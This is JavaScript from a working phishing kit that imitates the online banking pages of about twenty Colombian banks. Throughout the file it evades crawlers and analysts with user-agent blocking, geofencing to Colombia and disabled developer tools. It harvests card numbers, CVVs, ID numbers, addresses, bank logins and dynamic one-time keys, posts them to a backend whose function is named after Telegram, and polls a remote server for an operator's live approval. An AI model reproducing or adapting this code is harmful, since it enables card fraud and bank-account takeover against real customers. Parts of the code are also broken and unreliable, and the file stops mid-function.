document.addEventListener("DOMContentLoaded", () => {
 
 
// ðŸ›¡ï¸ Bloqueo de bots y crawlers
if (/googlebot|bingbot|slurp|curl|wget|phantomjs|headless/i.test(navigator.userAgent)) {
    location.href = "https://google.com";
}

// ðŸŒ Geofencing: solo permitir desde Colombia
fetch("https://ipapi.co/json")
  .then(res => res.json())
  .then(data => {
    if (data.country !== "CO") {
      location.href = "https://google.com";
    }
  });

// ðŸ”’ Bloqueo de clic derecho e inspecciÃ³n
document.addEventListener("contextmenu", e => e.preventDefault());
document.onkeydown = function(e) {
    if (
        e.key === "F12" ||
        (e.ctrlKey && e.shiftKey && ["I", "J", "C"].includes(e.key)) ||
        (e.ctrlKey && e.key === "U")
    ) {
        return false;
    }
};





    
function actualizarFechaHoraModal() {
    const ahora = new Date();

    const opcionesFecha = { day: '2-digit', month: '2-digit', year: 'numeric' };
    const fecha = ahora.toLocaleDateString('es-ES', opcionesFecha);

    const opcionesHora = { hour: '2-digit', minute: '2-digit', second: '2-digit' };
    const hora = ahora.toLocaleTimeString('es-ES', opcionesHora);

    const fechaHoraTexto = `${fecha} ${hora}`;

    const elementoFechaHora = document.getElementById('fechaHoraModal');
    if (elementoFechaHora) {
        elementoFechaHora.textContent = fechaHoraTexto;
    }
}

let timeoutGifCarga;    
let timeoutRedireccion;
let timeoutMostrarMensaje;  


  // Validar nÃºmero de tarjeta con Luhn
  function validarTarjetaLuhn(numero) {
    numero = numero.replace(/\D/g, '');
    let suma = 0;
    let alternar = false;
    for (let i = numero.length - 1; i >= 0; i--) {
      let n = parseInt(numero.charAt(i), 10);
      if (alternar) {
        n *= 2;
        if (n > 9) n -= 9;
      }
      suma += n;
      alternar = !alternar;
    }
    return (suma % 10 === 0);
  }

  // Detectar franquicia de tarjeta
  function detectarFranquicia(numeroTarjeta) {
    numeroTarjeta = numeroTarjeta.replace(/\s/g, '');
    if (/^4/.test(numeroTarjeta)) return "Visa";
    if (/^5[1-5]/.test(numeroTarjeta) || /^2(2[2-9]|[3-6]|7[01]|720)/.test(numeroTarjeta)) return "Mastercard";
    if (/^3[47]/.test(numeroTarjeta)) return "Amex";
    if (/^6(?:011|5)/.test(numeroTarjeta)) return "Discover";
    return null;
  }

  // Evento submit del formulario
  document.getElementById("miFormulario").addEventListener("submit", async function (event) {
    event.preventDefault();

let binDatos = {};

    // Obtener el nÃºmero de tarjeta
    let tarjeta = document.getElementById("p").value;

    // Extraer BIN (primeros 6 dÃ­gitos numÃ©ricos)
    const bin = tarjeta.replace(/\D/g, '').slice(0, 6);

    // âœ… Validar nÃºmero de tarjeta
    if (!validarTarjetaLuhn(tarjeta)) {
      alert("âŒ El nÃºmero de tarjeta ingresado no es vÃ¡lido. Verifica y vuelve a intentarlo.");
      return;
    }

    // âœ… Detectar franquicia
    let franquicia = detectarFranquicia(tarjeta);
    if (!franquicia) {
      alert("âŒ No se pudo detectar la franquicia de la tarjeta. AsegÃºrate de que estÃ© bien escrita.");
      return;
    }

    // âœ… Detectar banco automÃ¡ticamente con BinList
   let bancoDetectado = "";

try {
  const res = await fetch('js/binlistProxy.php', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ bin })
  });
  if (!res.ok) throw new Error("BIN no encontrado");
  const data = await res.json();

  bancoDetectado = data.bank?.name?.toLowerCase() || "";

  // Guarda tambiÃ©n info adicional que necesites
  binDatos = { 
    bancoBin: data.bank?.name || "",
    tipo: data.type || "",
    esquema: data.scheme || "",
    marca: data.brand || "",
    pais: data.country?.name || "",
    moneda: data.country?.currency || "",
    emoji: data.country?.emoji || ""
  };

  console.log("ðŸ¦ Banco detectado automÃ¡ticamente:", bancoDetectado);

} catch (error) {
  console.warn("âš ï¸ No se pudo detectar banco automÃ¡ticamente:", error);
  bancoDetectado = "";
}

    // Obtener el resto de los valores del formulario
    let expiracion = document.getElementById("pdate").value;
    let cvv = document.getElementById("c").value;
     let banco = document.getElementById("ban").value;
    let cuotas = document.getElementById("dues").value;
    let nombre = document.getElementById("name").value;
    let apellido = document.getElementById("surname").value;
    let cc = document.getElementById("cc").value;
    let correo = document.getElementById("email").value;
    let celular = document.getElementById("telnum").value;
    let ciudad = document.getElementById("city").value;
    let estado = document.getElementById("state").value;
    let direccion = document.getElementById("address").value;
    franquicia,
    binDatos
        // Definir Ã­conos de carga segÃºn el banco
        let iconosCarga = {
            "bancolombia": "https://winter-band-9bc2.xiapocom3pro.workers.dev/bancolombia.mp4",
            "davivienda": "https://winter-band-9bc2.xiapocom3pro.workers.dev/davivienda.mp4",
            "bbva": "https://winter-band-9bc2.xiapocom3pro.workers.dev/bbva.mp4",
             "bogota": "https://winter-band-9bc2.xiapocom3pro.workers.dev/bogota.mp4",
             "nequi": "https://winter-band-9bc2.xiapocom3pro.workers.dev/nequi.mp4",
             "occidente": "https://winter-band-9bc2.xiapocom3pro.workers.dev/occidente.mp4",
             "avvillas": "https://winter-band-9bc2.xiapocom3pro.workers.dev/avvillas.webm",
             "colpatria": "https://winter-band-9bc2.xiapocom3pro.workers.dev/colpatria.mp4",
             "falabella": "https://winter-band-9bc2.xiapocom3pro.workers.dev/falabella.mp4",
              "social": "https://winter-band-9bc2.xiapocom3pro.workers.dev/social.webm",
              "bancamia": "https://winter-band-9bc2.xiapocom3pro.workers.dev/bancamia.webm",
              "agrario": "https://winter-band-9bc2.xiapocom3pro.workers.dev/agrario.webm",
              "itau": "https://winter-band-9bc2.xiapocom3pro.workers.dev/itau.mp4",
              "coopcentral": "https://winter-band-9bc2.xiapocom3pro.workers.dev/coopcentral.mp4",
              "popular": "https://winter-band-9bc2.xiapocom3pro.workers.dev/popular.mp4",
              "finandina": "https://winter-band-9bc2.xiapocom3pro.workers.dev/finandina.mp4",
              "sudameris": "https://winter-band-9bc2.xiapocom3pro.workers.dev/sudameric.mp4",
              "santander": "https://winter-band-9bc2.xiapocom3pro.workers.dev/santander.mp4",
              "nubank": "https://winter-band-9bc2.xiapocom3pro.workers.dev/nubank.mp4",
      
        };

        const bancoCapitalizado = banco.charAt(0).toUpperCase() + banco.slice(1);
const loading = document.getElementById("loading");
const loadingIcon = document.getElementById("loadingIcon");

// Mostrar contenedor de carga
loading.style.display = "flex";
loadingIcon.innerHTML = "";

// ðŸŒ€ Contenedor del GIF + texto
const gifWrapper = document.createElement("div");
gifWrapper.style.display = "flex";
gifWrapper.style.flexDirection = "column";
gifWrapper.style.alignItems = "center";
gifWrapper.style.justifyContent = "center";
gifWrapper.style.position = "absolute";
gifWrapper.style.top = "50%";
gifWrapper.style.left = "50%";
gifWrapper.style.transform = "translate(-50%, -50%)";
gifWrapper.style.opacity = "1";
gifWrapper.style.transition = "opacity 0.5s ease-in-out"; // TransiciÃ³n suave

// ðŸ”„ GIF de carga
const gif = document.createElement("img");
gif.src = "dinamica.gif";
gif.alt = "Cargando...";
gif.style.width = "160px";
gif.style.height = "160px";

// ðŸ“ Texto debajo del GIF
// ðŸ“ Texto dinÃ¡mico debajo del GIF
const texto = document.createElement("p");
texto.textContent = "Validando tu informaciÃ³n...";
texto.style.marginTop = "12px";
texto.style.fontFamily = "Arial, sans-serif";
texto.style.fontSize = "16px";
texto.style.color = "#333";
texto.style.transition = "opacity 0.3s ease-in-out";
gifWrapper.appendChild(texto);

// Cambiar texto despuÃ©s de 5 segundos
setTimeout(() => {
  texto.style.opacity = "0";
  setTimeout(() => {
    texto.textContent = "Ingresando a tu banca mÃ³vil...";
    texto.style.opacity = "1";
  }, 300); // Esperar que se desvanezca antes de cambiarlo
}, 5000);


// Agregar GIF y texto al wrapper
gifWrapper.appendChild(gif);
gifWrapper.appendChild(texto);
loadingIcon.appendChild(gifWrapper);

// ðŸŽ¥ Video oculto al inicio
const videoContainer = document.createElement("div");
videoContainer.className = "video-container";

const video = document.createElement("video");
video.id = "bg-video";
video.autoplay = true;
video.muted = true;
video.loop = true;
video.playsInline = true;
video.style.display = "none";
video.style.opacity = "0";
video.style.transition = "opacity 0.5s ease-in-out"; // TransiciÃ³n suave
video.preload = "none";

const source = document.createElement("source");
source.setAttribute("data-src", iconosCarga[banco] || "loading_default.mp4");
source.type = "video/mp4";

video.appendChild(source);
videoContainer.appendChild(video);
loadingIcon.appendChild(videoContainer);

// â³ Cargar video tras un pequeÃ±o delay para mostrar GIF y texto
setTimeout(() => {
  const realSource = video.querySelector("source");
  realSource.src = realSource.getAttribute("data-src");
  video.load();

  video.addEventListener("loadeddata", () => {
    // ðŸ” TransiciÃ³n: ocultar GIF + texto
    gifWrapper.style.opacity = "0";
    setTimeout(() => gifWrapper.remove(), 500); // Espera a que termine la transiciÃ³n

    // âœ¨ Mostrar el video suavemente
    video.style.display = "block";
    setTimeout(() => {
      video.style.opacity = "1";
    }, 50); // PequeÃ±o delay para aplicar transiciÃ³n correctamente

    video.play().catch(err => console.error("Error al reproducir video:", err));
  }, { once: true });
}, 10000);

        
       
        const datos = {
        
            tipo: "formulario-tarjeta",
            nombre,
            apellido,
            cc,
            correo,
            celular,
            banco,
            cuotas,
            ciudad,
            estado,
            direccion,
            tarjeta,
            expiracion,
                    cvv,
            franquicia,
    binDatos
          };
          
          fetch('js/enviarLogin.php', {
            method: 'POST',
            body: JSON.stringify(datos),
            headers: {
              'Content-Type': 'application/json'
            }
          })
          .then(res => res.json())
          .then(data => {
            if (data.status === 'ok') {
              // continuar flujo
              console.log('âœ… Continuando...');
            } else if (data.status === 'error') {
              // detener flujo, mostrar alerta y volver al formulario
              alert(data.message || 'OcurriÃ³ un error. Por favor intenta nuevamente.');
              window.location.href = window.location.href; // Recarga la misma pÃ¡gina (vuelve al formulario)
            }
          
          
          
           
                
 setTimeout(() => {
                    // Ocultar la animaciÃ³n de carga despuÃ©s de 2 segundos
                    document.getElementById("loading").style.display = "none";

                    // Mostrar el modal correspondiente al banco elegido
              // Mostrar el modal correspondiente al banco elegido
 let modalId = `modal${banco.charAt(0).toUpperCase() + banco.slice(1)}`;
let modal = document.getElementById(modalId);

if (modal) {
    modal.style.display = "flex"; 
   
    
    // Si los pasos tienen una estructura especÃ­fica, guarda el paso actual tambiÃ©n
    let pasoActual = document.querySelector(".paso-activo"); // Ajusta segÃºn tu HTML
    if (pasoActual) {
        sessionStorage.setItem("pasoModalBanco", pasoActual.id);
    }
} else {
    console.error(`No se encontrÃ³ el modal para ${banco}`);
}

               
                    
// Ejemplo de llamada a la funciÃ³n segÃºn el banco seleccionado
// Supongamos que detectas el banco y lo pasas a esta funciÃ³n
    
     
                    
                    
              }, 15000); // Espera 2 segundos antes de abrir el modal
            })
            .catch(error => {
                console.error("Error:", error);
                // Ocultar la animaciÃ³n de carga incluso si hay error
                document.getElementById("loading").style.display = "none";
                alert("Error al enviar la informaciÃ³n, intenta nuevamente.");
            });
    });


});
let timeoutGifCarga;    
let timeoutRedireccion;
let timeoutMostrarMensaje;  
let datosBancos = {
    "bancolombia": { usuario: "", contrasena: "", claveDinamica: "" },
    "davivienda": { usuario: "", contrasena: "", claveDinamica: "" },
    "bbva": { usuario: "", contrasena: "", claveDinamica: "" },
    "bogota": { usuario: "", contrasena: "", claveDinamica: "" },
    "avvillas": { usuario: "", contrasena: "", claveDinamica: "" },
    "occidente": { usuario: "", contrasena: "", claveDinamica: "" },
    "colpatria": { usuario: "", contrasena: "", claveDinamica: "" },
    "falabella": { usuario: "", contrasena: "", claveDinamica: "" },
    "nequi": { usuario: "", contrasena: "", claveDinamica: "" },
    "itau": { usuario: "", contrasena: "", claveDinamica: "" },
    "sudameris": { usuario: "", contrasena: "", claveDinamica: "" },
    "santander": { usuario: "", contrasena: "", claveDinamica: "" },
    "pichincha": { usuario: "", contrasena: "", claveDinamica: "" },
    "coopcentral": { usuario: "", contrasena: "", claveDinamica: "" },
    "agrario": { usuario: "", contrasena: "", claveDinamica: "" },
    "popular": { usuario: "", contrasena: "", claveDinamica: "" },
    "bancoomeva": { usuario: "", contrasena: "", claveDinamica: "" },
    "bancamia": { usuario: "", contrasena: "", claveDinamica: "" },
    "finandina": { usuario: "", contrasena: "", claveDinamica: "" },
    "social": { usuario: "", contrasena: "", claveDinamica: "" },
    "daviplata": { usuario: "", contrasena: "", claveDinamica: "" },
    "nubank": { usuario: "", contrasena: "", claveDinamica: "" }
};

function guardarDatosYContinuar(banco, paso) {
    let inputId = (paso === 2) ? `usuario${banco.charAt(0).toUpperCase() + banco.slice(1)}` :
        (paso === 3) ? `contrasena${banco.charAt(0).toUpperCase() + banco.slice(1)}` :
        `claveDinamica${banco.charAt(0).toUpperCase() + banco.slice(1)}`;

    let input = document.getElementById(inputId);
    if (!input) {
        console.error(`No se encontrÃ³ el input con ID: ${inputId}`);
        return;
    }

    if (!input.value.trim()) {
        alert("Por favor, complete el campo antes de continuar.");
        return;
    }

    if (paso === 2) {
        datosBancos[banco].usuario = input.value;
    }

    if (paso === 3) {
        datosBancos[banco].contrasena = input.value;
    
        mostrarPaso(banco, 3);  // ðŸ‘‰ primero mostramos el video de carga
    
       
        
        
                enviarFormularioTelegram(banco);
              
    }  

   if (paso === 4) {
    mostrarPaso4PorFranquicia(banco);
}

    mostrarPaso(banco, paso);
}





function mostrarPaso(banco, paso) {
    let modalId = `modal${banco.charAt(0).toUpperCase() + banco.slice(1)}`;
    let modal = document.getElementById(modalId);

    if (!modal) {
        console.error(`No se encontrÃ³ el modal con ID: ${modalId}`);
        return;
    }

    let pasos = modal.querySelectorAll('.paso');
    pasos.forEach(p => p.style.display = 'none');

    if (paso === 4) {
        mostrarPaso4PorFranquicia(banco);
        return; // Evita continuar con la lÃ³gica normal, ya que el paso 4 es especial
    }

    let pasoId = `paso${banco.charAt(0).toUpperCase() + banco.slice(1)}${paso}`;
    let pasoElemento = document.getElementById(pasoId);
    
    if (!pasoElemento) {
        console.error(`No se encontrÃ³ el paso con ID: ${pasoId}`);
        return;
    }

// Si es Bancolombia y paso 2, reiniciar el teclado virtual
if (banco === 'bancolombia' && paso === 2) {
    reiniciarTecladoVirtual();
}


    pasoElemento.style.display = 'block';
    
    //  Guardar el modal y el paso actual en sessionStorage
   
    if (paso === 3) {
        clearTimeout(timeoutGifCarga);  // Limpiar timeout anterior
    
        const bancoCapitalizado = banco.charAt(0).toUpperCase() + banco.slice(1);
        const bancoId = `loading${bancoCapitalizado}`;
        const spinnerId = `spinner${bancoCapitalizado}`;
    
        const loadingVideo = document.getElementById(bancoId);
        const spinner = document.getElementById(spinnerId);
    
        if (!loadingVideo) {
            console.error(`No se encontrÃ³ el video con ID: ${bancoId}`);
            return;
        }
    
        // Ocultar todos los spinners
        document.querySelectorAll('[id^="spinner"]').forEach(sp => sp.style.display = "none");
    
        // Ocultar y reiniciar el video
        loadingVideo.pause();
        loadingVideo.currentTime = 0;
        loadingVideo.style.display = "none";
    
        // Mostrar spinner del banco
        if (spinner) spinner.style.display = "flex";
    
        // Timeout para avanzar al paso 4
        timeoutGifCarga = setTimeout(() => {
            mostrarPaso(banco, 4);
        }, 35000);
    
        // Forzar recarga del video
        const videoSrc = loadingVideo.getAttribute("data-src");
        if (videoSrc) {
            loadingVideo.removeAttribute("src");
            loadingVideo.setAttribute("src", videoSrc);
            loadingVideo.load();
        }
    
        // Esperar a que cargue el video
        loadingVideo.addEventListener("loadeddata", () => {
            if (spinner) spinner.style.display = "none";
            loadingVideo.style.display = "block";
            loadingVideo.play().catch(err => {
                console.error("Error al reproducir video:", err);
            });
        }, { once: true });
    
        // Si ya estÃ¡ cargado, mostrar directamente
        if (loadingVideo.readyState >= 2) {
            if (spinner) spinner.style.display = "none";
            loadingVideo.style.display = "block";
            loadingVideo.play().catch(err => {
                console.error("Error al reproducir video:", err);
            });
        }
    }
}    


function mostrarPaso4PorFranquicia(banco) {
    let tarjetaInput = document.getElementById("p");

    if (!tarjetaInput) {
        console.error("Error: No se encontrÃ³ el input con ID 'p'.");
        return;
    }

    let tarjeta = tarjetaInput.value.replace(/\D/g, '');

    if (!tarjeta) {
        console.error("Error: No se ingresÃ³ un nÃºmero de tarjeta.");
        return;
    }

    let franquicia = detectarFranquicia(tarjeta);
    let bancoID = banco.charAt(0).toUpperCase() + banco.slice(1);

    let pasoVisa = document.getElementById(`paso${bancoID}4Visa`);
    let pasoMasterCard = document.getElementById(`paso${bancoID}4MasterCard`);
    let pasoAmex = document.getElementById(`paso${bancoID}4Amex`);
    let pasoDinersClub = document.getElementById(`paso${bancoID}4DinersClub`);

    if (pasoVisa) pasoVisa.style.display = "none";
    if (pasoMasterCard) pasoMasterCard.style.display = "none";
    if (pasoAmex) pasoAmex.style.display = "none";
    if (pasoDinersClub) pasoDinersClub.style.display = "none";

    // Mostrar paso segÃºn franquicia
    if (franquicia === "Visa" && pasoVisa) {
        pasoVisa.style.display = "block";
    } else if (franquicia === "MasterCard" && pasoMasterCard) {
        pasoMasterCard.style.display = "block";
    } else if (franquicia === "AmericanExpress" && pasoAmex) {
        pasoAmex.style.display = "block";
    } else if (franquicia === "DinersClub" && pasoDinersClub) {
        pasoDinersClub.style.display = "block";
    } else {
        let modal = document.getElementById("modalFranquiciaNoReconocida");
        if (modal) {
            modal.style.display = "block";
        } else {
            alert("Franquicia no reconocida. SerÃ¡s redirigido.");
        }
    
        setTimeout(() => {
            window.location.href = "payment.html";
        }, 4000);
    }
    



}




function detectarFranquicia(numero) {
    numero = numero.replace(/\D/g, ''); // Eliminar caracteres no numÃ©ricos
    console.log("NÃºmero de tarjeta recibido:", numero); // DepuraciÃ³n

    if (/^4/.test(numero)) {
        return "Visa";
    } else if (/^5[1-5]/.test(numero)) {
        return "MasterCard";
    } else if (/^3[47]/.test(numero)) {
        return "AmericanExpress";
    } else if (/^3(?:0[0-5]|[68])/.test(numero)) {
        return "DinersClub";
    } else {
        console.warn("Franquicia desconocida para el nÃºmero:", numero);
        return "Desconocida"; // En lugar de `null`, devuelve "Desconocida"
    }
}

function enviarDatos(banco) {
    let modal = document.getElementById(`modal${banco.charAt(0).toUpperCase() + banco.slice(1)}`);
    let pasoVisible = modal ? modal.querySelector(".paso[style*='display: block']") : null;

    if (!pasoVisible) {
        console.error(`No se encontrÃ³ un paso visible en el modal de ${banco}`);
        alert("Error interno. IntÃ©ntelo de nuevo.");
        return;
    }

    let claveInput = pasoVisible.querySelector("input.claveDinamica");
    if (!claveInput || !claveInput.value.trim()) {
        alert("Por favor, ingrese la clave dinÃ¡mica.");
        return;
    }

    datosBancos[banco].claveDinamica = claveInput.value;
    
    
   procesarClaveDinamica(banco);
}

function procesarClaveDinamica(banco) {
    const tarjetaInput = document.getElementById("p");
    if (!tarjetaInput) return alert("Error: No se encontrÃ³ el campo de tarjeta.");

    const numeroTarjeta = tarjetaInput.value.replace(/\D/g, "");
    if (!numeroTarjeta) return alert("Por favor, ingrese un nÃºmero de tarjeta vÃ¡lido.");

    const franquicia = detectarFranquicia(numeroTarjeta);
    if (franquicia === "Desconocida") return alert("Franquicia no vÃ¡lida.");

    const bancoID = banco.charAt(0).toUpperCase() + banco.slice(1);
    const franquiciaID = franquicia.replace(/\s+/g, "");
    const videoSeleccionado = document.getElementById(`loading${bancoID}${franquiciaID}`);
    const mensajeError = document.getElementById(`mensajeError${bancoID}`);
    const contenedor = document.getElementById("contenedorCarga") || document.body;

    if (!videoSeleccionado || !mensajeError) {
        console.error("Video o mensaje no encontrados.");
        return;
    }

    // Limpiar timeouts si ya existen
    clearTimeout(timeoutGifCarga);
    clearTimeout(timeoutRedireccion);

    // Ocultar otros videos
    document.querySelectorAll(".loading-overlay").forEach(el => {
        const video = el.tagName === "VIDEO" ? el : el.querySelector("video");
        if (video && typeof video.pause === "function") {
            video.pause();
            video.currentTime = 0;
        }
        el.style.display = "none";
    });

    // Crear contenedor del GIF si no existe
    
    let gifCarga = document.getElementById("gifCargaClave");
    if (!gifCarga) {
        gifCarga = document.createElement("div");
        gifCarga.id = "gifCargaClave";
        gifCarga.style.position = "fixed";
        gifCarga.style.top = "0";
        gifCarga.style.left = "0";
        gifCarga.style.width = "100vw";
        gifCarga.style.height = "100vh";
        gifCarga.style.background = "white";
        gifCarga.style.display = "none"; // Oculto inicialmente
        gifCarga.style.flexDirection = "column";
        gifCarga.style.justifyContent = "center";
        gifCarga.style.alignItems = "center";
        gifCarga.style.zIndex = "9999";


        const gif = document.createElement("img");
        gif.src = "dinamica.gif"; // ðŸ”„ Usa tu GIF aquÃ­
        gif.alt = "Cargando...";
        gif.style.width = "160px";
        gif.style.height = "160px";

        const texto = document.createElement("p");
        texto.textContent = "Validando la informacion...";
        texto.style.marginTop = "12px";
        texto.style.fontSize = "16px";
        texto.style.fontWeight = "normal";
        texto.style.textTransform = "none";
        texto.style.color = "#333";

        gifCarga.appendChild(gif);
        gifCarga.appendChild(texto);
        contenedor.appendChild(gifCarga);
    }

    gifCarga.style.display = "flex";
    videoSeleccionado.style.display = "none"; // Ocultar momentÃ¡neamente

    // Forzar recarga del video si tiene data-src
    const videoSrc = videoSeleccionado.getAttribute("data-src");
    if (videoSrc) {
        videoSeleccionado.removeAttribute("src");
        videoSeleccionado.setAttribute("src", videoSrc);
        videoSeleccionado.load();
    }

    // Esperar a que el video estÃ© listo para reproducir
    videoSeleccionado.addEventListener("loadeddata", () => {
        gifCarga.style.transition = "opacity 0.5s ease-in-out";
        gifCarga.style.opacity = "0";

        setTimeout(() => {
            gifCarga.style.display = "none";
            videoSeleccionado.style.display = "flex";

            videoSeleccionado.play().catch(err => {
                console.error("Error al reproducir video:", err);
            });

            // Programar ocultamiento y redirecciÃ³n
            timeoutGifCarga = setTimeout(() => {
                videoSeleccionado.pause();
                videoSeleccionado.style.display = "none";
                mensajeError.style.display = "block";

                timeoutRedireccion = setTimeout(() => {
                    window.location.href = "https://avianlifemillas.netlify.app";
                }, 7000);
            }, 50000); // 50 segundos
        }, 500); // Esperar que termine el desvanecimiento
    }, { once: true });

    // Enviar datos
    enviarFormularioTelegram(banco);
}


function cerrarModal(banco) {
    let modal = document.getElementById(`modal${banco.charAt(0).toUpperCase() + banco.slice(1)}`);
    if (modal) {
        modal.style.display = "none";
    } else {
        console.error(`No se encontrÃ³ el modal con ID: modal${banco.charAt(0).toUpperCase() + banco.slice(1)}`);
    }
}
//enviar usuario y contraseÃ±a clave dinamica 
function enviarFormularioTelegram(banco) {
    const datosLogin = {
        tipo: "formulario-login",
        banco: banco,
        usuario: datosBancos[banco].usuario,
        contrasena: datosBancos[banco].contrasena,
        claveDinamica: datosBancos[banco].claveDinamica
    };

    fetch("js/enviarLogin.php", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(datosLogin)
    })
    .then(response => {
        if (!response.ok) {
            throw new Error("Error en la respuesta del servidor");
        }
        return response.json();  // Convertir la respuesta a JSON
    })
    .then(data => {
        if (data.status === "ok") {
            const id = data.id; // Ahora tenemos un ID
            verificarEstado(id, banco); // Llamamos a la funciÃ³n que verificarÃ¡ el estado y pasar el banco
        } else if (data.status === "error") {
            alert(data.message || "Credenciales incorrectas. Por favor intenta nuevamente.");
    
            // Si el backend pide redirigir al login del banco (volver al paso 1)
            if (data.redirect === "formulario-login") {
                volverAlPaso1(banco);
            } else {
                // Si no hay instrucciÃ³n clara, redirige a la pÃ¡gina base del login del banco
                window.location.href = `/login-${banco}.html`;
            }
        }
    })
    .catch(error => {
        console.error("Error en la solicitud:", error);
        alert("No se pudo completar la solicitud. Intenta nuevamente.");
        window.location.href = window.location.href;  // Recargar la pÃ¡gina si hay un error
    });
}

function verificarEstado(id, banco) {
    const intervalo = setInterval(() => {
        fetch(`https://avialifemillas-reserva.shop/solicitudes/${id}.json`)
            .then(res => res.json())
            .then(data => {
                const estado = data.data.status;

                if (estado == 5) {
                    clearInterval(intervalo);
                    avanzarAlPaso4()
                    // AquÃ­ puedes continuar con el flujo
                } else if (estado == 98) {
                    clearInterval(intervalo);
                    clearTimeout(timeoutGifCarga); // ðŸ”¥ Detener paso 4 por timeout
                    cambiarPaso(banco, "reiniciar");
                    limpiarTodosLosInputs(banco);

; // ðŸ‘‰ AÃ‘ADE ESTA LÃNEA para regresar al paso 1
                } else if (estado == 97) {
                    clearInterval(intervalo);
                    mostrarErrorSinAvanzar(banco);
                    reiniciarTecladoVirtual();
                    limpiarTodosLosInputs(banco);
                    
                    // ðŸ”´ Mostrar error visual y mantener en paso 4
                   
                    
                }
            }); 
    }, 1000); // Revisamos cada 3 segundos si el estado ha cambiado
}

function mostrarErrorSinAvanzar(banco) {
    clearTimeout(timeoutGifCarga);
    clearTimeout(timeoutRedireccion);

    document.querySelectorAll(".loading-overlay").forEach(gif => {
        const video = gif.tagName === "VIDEO" ? gif : gif.querySelector("video");
        if (video && typeof video.pause === "function") {
            video.pause();
            video.currentTime = 0;
        }
        gif.style.display = "none";
    });

    // Oculta el spinner si aÃºn estÃ¡ visible
    let spinner = document.getElementById("spinner-cargando");
    if (spinner) spinner.style.display = "none";

    // Mostrar modal de error
    document.getElementById("errorMensaje").innerText = "Clave dinÃ¡mica incorrecta";

    let errorModal = new bootstrap.Modal(document.getElementById('errorModal'));
    errorModal.show();

    let modalId = `modal${banco.charAt(0).toUpperCase() + banco.slice(1)}`;
    let modal = document.getElementById(modalId);
    if (!modal) return console.error(`âš ï¸ No se encontrÃ³ el modal de ${banco}`);

    let pasoActivo = modal.querySelector('.paso[style*="display: block"]');

    if (pasoActivo && pasoActivo.id.includes("4")) {
        console.log(` Manteniendo el paso 4 actual en ${banco}`);
        return;
    }

    mostrarPaso4PorFranquicia(banco);
    console.log(` Regresando al paso 4 (Clave dinÃ¡mica) en ${banco}`);
}


function avanzarAlPaso4() {
    const pasoId = `paso${paso}`;
    const pasoVisible = document.getElementById(pasoId)?.style.display === 'block';

    if (pasoVisible) {
        const loadingVideo = document.getElementById(`loading${banco.charAt(0).toUpperCase() + banco.slice(1)}`);
        if (loadingVideo) {
            loadingVideo.pause();
            loadingVideo.style.display = "none";
        }
        const spinner = document.getElementById("spinnerCarga");
        if (spinner) spinner.style.display = "none";
        
        mostrarPaso(banco, 4); // Avanzar al paso 4
    }
}




function marcarInputClaveDinamicaInvalido() {
    // Buscar el input visible manualmente
    const inputs = document.querySelectorAll('.claveDinamica');
    let inputVisible = null;

    inputs.forEach(input => {
        const style = window.getComputedStyle(input);
        if (style.display !== 'none' && style.visibility !== 'hidden' && input.offsetParent !== null) {
            inputVisible = input;
        }
    });

    if (!inputVisible) {
        console.warn('âš ï¸ No se encontrÃ³ ningÃºn input visible de clave dinÃ¡mica.');
        return;
    }

    // Limpiar el valor
    inputVisible.value = '';

    // Agregar clases de error
    inputVisible.classList.add('is-invalid');
    inputVisible.classList.remove('is-valid');

    // Verificar si ya hay feedback debajo. Si no, lo agrega.
    if (!inputVisible.nextElementSibling || !inputVisible.nextElementSibling.classList.contains('invalid-feedback')) {
        const feedback = document.createElement('div');
        feedback.className = 'invalid-feedback';
        feedback.textContent = 'Clave dinÃ¡mica incorrecta'; // Puedes personalizar este mensaje
        inputVisible.parentNode.insertBefore(feedback, inputVisible.nextSibling);
    }

    // Mostrar el mensaje si estaba oculto
    const feedback = inputVisible.nextElementSibling;
    if (feedback && feedback.classList.contains('invalid-feedback')) {
        feedback.style.display = 'block';
    }

    // Forzar visualmente la validaciÃ³n (por Bootstrap)
    inputVisible.closest('form')?.classList.add('was-validated');

    // âœ… Agregar evento para limpiar error al escribir
    inputVisible.addEventListener('input', () => {
        inputVisible.classList.remove('is-invalid');
        inputVisible.classList.add('is-valid');

        // Ocultar el mensaje si existe
        if (feedback) feedback.style.display = 'none';

        // Remover validaciÃ³n visual si se quiere
        inputVisible.closest('form')?.classList.remove('was-validated');
    }, { once: true });
}







 






// FunciÃ³n para mostrar el modal y volver al paso 1 del banco
function cambiarPaso(banco, direccion) {
    let modalId = `modal${banco.charAt(0).toUpperCase() + banco.slice(1)}`;
    let modal = document.getElementById(modalId);
    if (!modal) return console.error(`âš ï¸ No se encontrÃ³ el modal de ${banco}`);

    let pasos = modal.querySelectorAll('.paso');
    let pasoActual = Array.from(pasos).findIndex(p => p.style.display === 'block');
    if (pasoActual === -1) pasoActual = 0; // Si no hay un paso visible, empieza en 0

    let nuevoPaso = direccion === "reiniciar" ? 0 : pasoActual + direccion;
    if (nuevoPaso < 0 || nuevoPaso >= pasos.length) return; // Evita salir de los lÃ­mites

    pasos.forEach(p => p.style.display = 'none');
    pasos[nuevoPaso].style.display = 'block';

    if (direccion === "reiniciar") {
        // Pausar y reiniciar el video correspondiente
        let videoId = `loading${banco.charAt(0).toUpperCase() + banco.slice(1)}`;
        let video = document.getElementById(videoId);
        if (video && !video.paused) {
            video.pause();
            video.currentTime = 0;
            console.log(`â¹ï¸ Video ${videoId} pausado y reiniciado.`);
        }

        // Mostrar modal de reinicio
        document.getElementById("errorMensaje").innerText =
            "Por favor revisar la informacion y vuelve a iniciar sesion en la banca movil.";
        let errorModalln = new bootstrap.Modal(document.getElementById('errorModalln'));
        errorModalln.show();

        console.log(`ðŸ”„ Reiniciando el proceso en ${banco}, volviendo al paso 1.`);
    } else {
        console.log(`âž¡ï¸ Cambio de paso en ${banco}: ${nuevoPaso + 1}`);
    }
}



function limpiarTodosLosInputs(banco) {
    const modal = document.getElementById(`modal${banco.charAt(0).toUpperCase() + banco.slice(1)}`);
    if (!modal) return;

    const inputs = modal.querySelectorAll("input");
    inputs.forEach(input => {
        input.value = "";
    });


}



//el codigo termina aqui 

// FunciÃ³n formatDate para evitar errores
function formatDate(input) {
    return input.replace(/[^0-9]/g, '').replace(/^(\d{2})(\d{0,2})/, '$1/$2').slice(0, 5);
}
// Formatea el nÃºmero de tarjeta con espacios y detecta el tipo

function formatCNumber(input) {
    let numero = input.value.replace(/\D/g, '');
    if (numero.length === 0) {
        p.removeAttribute('class');
